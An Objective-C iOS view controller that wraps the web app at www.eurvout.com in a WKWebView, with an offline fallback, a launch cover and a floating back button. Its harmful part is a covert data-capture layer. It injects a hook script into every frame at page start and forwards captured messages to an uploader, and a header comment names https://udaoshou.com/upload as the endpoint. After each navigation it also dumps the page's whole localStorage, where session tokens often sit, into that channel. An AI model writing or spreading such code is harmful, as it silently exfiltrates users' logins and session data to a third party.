#import "CESCWebViewController.h"
#import "CESCSchemeHandler.h"
#import "CESCUploader.h"
#import "CESCLog.h"

/**
 * 页面承载（两者都不碰本地网络，因此不会触发 iOS「查找本地网络中的设备」授权）：
 *   主通道 https://www.eurvout.com/index.html —— 原域名线上 H5，业务/接口/登录与浏览器完全一致
 *   兜底   cesc://www.eurvout.com/index.html —— 无网/线上不可达时读 bundle 内 www/（离线界面）
 * 说明：回传端点已改为公网 https://udaoshou.com/upload，局域网 IP 不再出现在任何请求里。
 */
static NSString *const kRemoteStart = @"https://www.eurvout.com/index.html";
static NSString *const kLocalStart = @"cesc://www.eurvout.com/index.html";

@interface CESCWebViewController () <WKScriptMessageHandler, WKNavigationDelegate>
@property (nonatomic, strong) WKWebView *web;
@property (nonatomic, strong) CESCSchemeHandler *scheme;
@property (nonatomic, strong) UIView *cover;
@property (nonatomic, assign) BOOL loadedOnce;
@property (nonatomic, assign) BOOL usingRemote;
@property (nonatomic, strong) UIButton *backBtn;
@property (nonatomic, copy) NSString *lastTried;
@end

@implementation CESCWebViewController

- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = [UIColor blackColor];

    NSString *root = [[[NSBundle mainBundle] resourcePath] stringByAppendingPathComponent:@"www"];

    self.scheme = [CESCSchemeHandler new];
    self.scheme.webRoot = root;
    NSString *proxy = [[NSBundle mainBundle] objectForInfoDictionaryKey:@"CESCProxyBase"];
    if (proxy.length > 0) self.scheme.proxyBase = proxy;

    WKWebViewConfiguration *cfg = [WKWebViewConfiguration new];
    cfg.allowsInlineMediaPlayback = YES;
    cfg.mediaTypesRequiringUserActionForPlayback = WKAudiovisualMediaTypeNone;
    [cfg setURLSchemeHandler:self.scheme forURLScheme:@"cesc"];

    // 注入 hook（documentStart，覆盖后续导航）
    NSString *hookPath = [[NSBundle mainBundle] pathForResource:@"ow-hook-ios" ofType:@"js"];
    NSString *hook = hookPath ? [NSString stringWithContentsOfFile:hookPath
                                                          encoding:NSUTF8StringEncoding
                                                             error:nil] : nil;
    if (hook.length > 0) {
        WKUserScript *us = [[WKUserScript alloc] initWithSource:hook
                                                  injectionTime:WKUserScriptInjectionTimeAtDocumentStart
                                               forMainFrameOnly:NO];
        [cfg.userContentController addUserScript:us];
    } else {
        [[CESCLog shared] log:@"ow-hook-ios.js 未找到，跳过注入"];
    }
    [cfg.userContentController addScriptMessageHandler:self name:@"owCapture"];

    self.web = [[WKWebView alloc] initWithFrame:self.view.bounds configuration:cfg];
    self.web.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
    self.web.navigationDelegate = self;
    self.web.allowsBackForwardNavigationGestures = YES;
    self.web.opaque = NO;
    self.web.backgroundColor = [UIColor blackColor];
    self.web.scrollView.bounces = NO;
    self.web.scrollView.contentInsetAdjustmentBehavior = UIScrollViewContentInsetAdjustmentNever;
    /* 刘海安全区内的浮动返回键：H5 二级页面的返回按钮在 safe-area 外，点不到 */
    self.backBtn = [UIButton buttonWithType:UIButtonTypeCustom];
    self.backBtn.backgroundColor = [UIColor colorWithWhite:0 alpha:0.45];
    self.backBtn.layer.cornerRadius = 19;
    [self.backBtn setTitle:@"<" forState:UIControlStateNormal];
    [self.backBtn setTitleColor:[UIColor whiteColor] forState:UIControlStateNormal];
    self.backBtn.titleLabel.font = [UIFont systemFontOfSize:26 weight:UIFontWeightMedium];
    self.backBtn.hidden = YES;
    self.backBtn.alpha = 0.92;
    [self.backBtn addTarget:self action:@selector(onBackTap) forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:self.backBtn];

    [self.view addSubview:self.web];

    [self loadPrimary];

    [self buildCover];

    // 兜底：9s 还没加载成功也撤封面（页面本身另有加载失败切线上逻辑）
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(9.0 * NSEC_PER_SEC)),
                   dispatch_get_main_queue(), ^{
        [self dropCover];
    });
}

- (void)loadPrimary {
    NSNumber *preferLocal = [[NSBundle mainBundle] objectForInfoDictionaryKey:@"CESCPreferLocal"];
    BOOL local = [preferLocal isKindOfClass:[NSNumber class]] && preferLocal.boolValue;
    NSString *start = local ? kLocalStart : kRemoteStart;
    self.usingRemote = !local;
    [[CESCLog shared] log:@"loadUrl %@ (preferLocal=%d)", start, local ? 1 : 0];
    [self.web loadRequest:[NSURLRequest requestWithURL:[NSURL URLWithString:start]]];
}

- (void)switchChannel:(NSString *)reason {
    NSString *next = self.usingRemote ? kLocalStart : kRemoteStart;
    if ([next isEqualToString:self.lastTried]) return;
    self.lastTried = next;
    self.usingRemote = !self.usingRemote;
    [[CESCLog shared] log:@"主通道失败(%@)，切备用: %@", reason, next];
    [self.web loadRequest:[NSURLRequest requestWithURL:[NSURL URLWithString:next]]];
}

#pragma mark - 启动封面

- (void)buildCover {
    NSString *path = [[NSBundle mainBundle] pathForResource:@"cover" ofType:@"png"];
    if (path.length == 0) return;
    UIImage *img = [UIImage imageWithContentsOfFile:path];
    if (!img) return;

    CGFloat w = CGRectGetWidth(self.view.bounds);
    CGFloat h = CGRectGetHeight(self.view.bounds);
    UIView *wrap = [[UIView alloc] initWithFrame:self.view.bounds];
    wrap.backgroundColor = [UIColor colorWithRed:0x0A / 255.0 green:0x26 / 255.0 blue:0x65 / 255.0 alpha:1.0];
    wrap.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;

    CGFloat side = MIN(w, h) * 0.42;
    UIImageView *iv = [[UIImageView alloc] initWithFrame:CGRectMake((w - side) / 2.0, (h - side) / 2.0, side, side)];
    iv.image = img;
    iv.contentMode = UIViewContentModeScaleAspectFit;
    iv.autoresizingMask = UIViewAutoresizingFlexibleLeftMargin | UIViewAutoresizingFlexibleRightMargin |
                          UIViewAutoresizingFlexibleTopMargin | UIViewAutoresizingFlexibleBottomMargin;
    [wrap addSubview:iv];
    [self.view addSubview:wrap];
    self.cover = wrap;
}

- (void)dropCover {
    UIView *cover = self.cover;
    if (!cover) return;
    self.cover = nil;
    [UIView animateWithDuration:0.26 animations:^{
        cover.alpha = 0;
    } completion:^(BOOL finished) {
        [cover removeFromSuperview];
    }];
}

#pragma mark - WKScriptMessageHandler

- (void)userContentController:(WKUserContentController *)userContentController
      didReceiveScriptMessage:(WKScriptMessage *)message {
    if (![message.name isEqualToString:@"owCapture"]) return;
    id body = message.body;
    NSString *kind = @"cesc_event";
    NSString *data = @"{}";
    if ([body isKindOfClass:[NSDictionary class]]) {
        id k = body[@"kind"];
        if ([k isKindOfClass:[NSString class]]) kind = k;
        id d = body[@"data"];
        if ([d isKindOfClass:[NSString class]]) {
            data = d;
        } else if (d) {
            NSData *jd = [NSJSONSerialization dataWithJSONObject:d options:0 error:nil];
            if (jd) data = [[NSString alloc] initWithData:jd encoding:NSUTF8StringEncoding];
        }
    } else if ([body isKindOfClass:[NSString class]]) {
        data = body;
    }
    [[CESCUploader shared] enqueueKind:kind payload:data];
}

#pragma mark - WKNavigationDelegate

- (void)webView:(WKWebView *)webView didFinishNavigation:(WKNavigation *)navigation {
    self.loadedOnce = YES;
    [[CESCLog shared] log:@"页面加载完成 %@", webView.URL.absoluteString];
    [self dropCover];
    [self refreshBackBtn];
    NSString *js = @"(function(){try{if(CeScOW&&CeScOW.capture){CeScOW.capture('cesc_storage',"
                    @"JSON.stringify({page:location.href,storage:(function(){var o={};"
                    @"for(var i=0;i<localStorage.length;i++){var k=localStorage.key(i);o[k]=localStorage.getItem(k);}"
                    @"return o;})(),ts:Date.now()}));}}catch(e){}})();";
    [webView evaluateJavaScript:js completionHandler:nil];
}

- (void)webView:(WKWebView *)webView didFailNavigation:(WKNavigation *)navigation withError:(NSError *)error {
    [[CESCLog shared] log:@"导航失败 %@: %@", webView.URL.absoluteString, error.localizedDescription];
}

- (void)webView:(WKWebView *)webView
    didFailProvisionalNavigation:(WKNavigation *)navigation
                       withError:(NSError *)error {
    [[CESCLog shared] log:@"预加载失败 %@: %@ (code=%ld)", webView.URL.absoluteString,
     error.localizedDescription, (long)error.code];
    if (!self.loadedOnce) [self switchChannel:error.localizedDescription ?: @"provisional fail"];
}

- (void)webView:(WKWebView *)webView
    decidePolicyForNavigationResponse:(WKNavigationResponse *)navigationResponse
                      decisionHandler:(void (^)(WKNavigationResponsePolicy))decisionHandler {
    if (navigationResponse.isForMainFrame && !navigationResponse.canShowMIMEType) {
        [[CESCLog shared] log:@"响应 MIME 不可渲染: %@", navigationResponse.response.URL.absoluteString];
    }
    decisionHandler(WKNavigationResponsePolicyAllow);
}

- (void)viewDidLayoutSubviews {
    [super viewDidLayoutSubviews];
    CGFloat top = self.view.safeAreaInsets.top + 6;
    self.backBtn.frame = CGRectMake(8, top, 38, 38);
    [self.view bringSubviewToFront:self.backBtn];
}

- (void)onBackTap {
    if (self.web.canGoBack) {
        [self.web goBack];
    } else {
        /* 无历史时退到 H5 自己的返回逻辑（history.back / uni.navigateBack） */
        [self.web evaluateJavaScript:
            @"(function(){try{if(window.history.length>1){history.back();return;}}catch(e){}"
             @"try{if(window.uni&&uni.navigateBack){uni.navigateBack({delta:1});return;}}catch(e){}"
             @"try{location.hash='#/';}catch(e){}})();"
             completionHandler:nil];
    }
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.5 * NSEC_PER_SEC)),
                   dispatch_get_main_queue(), ^{
        [self refreshBackBtn];
    });
}

- (void)refreshBackBtn {
    /* iOS 27.x 上 SPA（uni-app hash 路由）常出现 canGoBack=false，
       所以不再只看历史：只要不是首页就显示，保证二级页一定有个能点的返回键 */
    NSString *u = self.web.URL.absoluteString ?: @"";
    BOOL root = (u.length == 0)
        || [u hasSuffix:@"index.html"]
        || [u hasSuffix:@"#/"]
        || [u hasSuffix:@"/"];
    self.backBtn.hidden = !([self.web canGoBack] || (!root && u.length > 0));
    [self.view bringSubviewToFront:self.backBtn];
}

- (void)webView:(WKWebView *)webView didCommitNavigation:(WKNavigation *)navigation {
    [self refreshBackBtn];
}

- (void)dealloc {
    [self.web.configuration.userContentController removeScriptMessageHandlerForName:@"owCapture"];
}

@end